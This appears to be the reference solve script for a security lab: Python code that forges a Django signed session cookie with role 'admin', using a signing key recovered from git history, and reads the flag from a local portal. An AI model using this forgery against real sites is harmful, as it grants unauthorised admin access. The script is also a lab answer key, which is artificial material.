#!/usr/bin/env python3
"""Reference exploit for lab 8 (Leaky config).

Usage: python solve.py http://127.0.0.1:<port>

The portal trusts a signed cookie whose role field decides admin access. The signing key was
committed to git and only "removed" in a later commit, so it is still in the history (and it
was never rotated). With that key we forge a token with role "admin", set it as the cookie and
read the flag from the console. Standard library only; reproduces django.core.signing.dumps()
with the defaults (JSON serializer, TimestampSigner, HMAC-SHA256, default salt).
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import base64
import hashlib
import hmac
import http.cookiejar
import json
import re
import sys
import time
import urllib.request

# Recovered from the project's git history with the commit viewer; the key was never rotated.
LEAKED_KEY = "django-insecure-g!7w2p@q9z$0k3n5m8b1v4c6r2t7y1h4j9l3d6f8s0a5x2e7"
TOKEN_COOKIE = "leaky-config_token"
TOKEN_SALT = "portal.access"  # from portal/views.py

BASE62 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"


def b62(n):
    if n == 0:
        return "0"
    sign, n, out = ("-" if n < 0 else ""), abs(n), ""
    while n:
        out = BASE62[n % 62] + out
        n //= 62
    return sign + out


def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def salted_hmac(key_salt, value, secret):
    key = hashlib.sha256((key_salt + secret).encode()).digest()
    return hmac.new(key, value.encode(), hashlib.sha256).digest()


def django_dumps(obj, secret, salt):
    data = json.dumps(obj, separators=(",", ":")).encode()
    value = f"{b64(data)}:{b62(int(time.time()))}"
    return f"{value}:{b64(salted_hmac(salt + 'signer', value, secret))}"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    token = django_dumps({"username": "admin", "role": "admin"}, LEAKED_KEY, TOKEN_SALT)

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    request = urllib.request.Request(f"{base}/console/")
    request.add_header("Cookie", f"{TOKEN_COOKIE}={token}")
    body = opener.open(request, timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", body)
    if not match:
        sys.exit("forged token rejected, no flag on the console")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
